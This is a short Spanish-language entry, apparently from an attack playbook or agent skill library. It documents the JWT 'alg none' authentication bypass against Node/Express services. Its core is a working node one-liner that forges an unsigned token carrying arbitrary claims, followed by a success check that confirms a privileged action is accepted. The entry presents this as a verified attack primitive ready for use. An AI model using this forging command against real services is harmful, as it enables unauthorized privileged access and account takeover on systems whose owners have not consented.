---
type: primitive
class: jwt-attack
tags: [jwt, node, express, jsonwebtoken, auth-bypass]
created: 2026-12-22
verified: true
---

# Primitiva: JWT sin firma (alg none)

**Qué es:** el verificador obedece el `alg` del token y acepta uno sin firma.
**Aplica a:** librerías JWT antiguas o mal configuradas que no fijan algoritmos.

**Uso:**
```bash
node -e 'const b=o=>Buffer.from(JSON.stringify(o)).toString("base64url");
console.log(b({alg:"none",typ:"JWT"})+"."+b(JSON.parse(process.argv[1]))+".")' "$CLAIMS_JSON"
```

**Señal de éxito:** acción privilegiada aceptada; el mismo token con firma alterada da 401.
**Referencias:** RFC 8725 §3.1; skill `jwt-analysis`.
